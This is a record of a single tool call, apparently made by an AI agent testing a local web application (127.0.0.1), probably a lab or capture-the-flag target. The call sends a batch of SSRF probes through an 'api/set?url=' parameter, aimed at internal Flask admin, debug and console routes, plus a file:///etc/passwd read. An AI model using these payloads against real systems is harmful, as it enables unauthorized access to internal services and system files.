# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, check response bodies for SSRF confirmation","directly_call_identifier":"ssrf_protocol_and_route_enum","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32862","concurrent":7,"max-body-size":8192,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_[current-nonce]|\u003e\n/api/set?url=http://127.0.0.1:8081/\n/api/set?url=file:///etc/passwd\n/api/set?url=http://flask_api:8081/\n/api/set?url=http://flask_api:8081/script\n/api/set?url=http://flask_api:8081/admin\n/api/set?url=http://flask_api:8081/debug\n/api/set?url=http://flask_api:8081/console\n\u003c|TOOL_PARAM_paths_END_[current-nonce]|\u003e","timeout":15}}
```

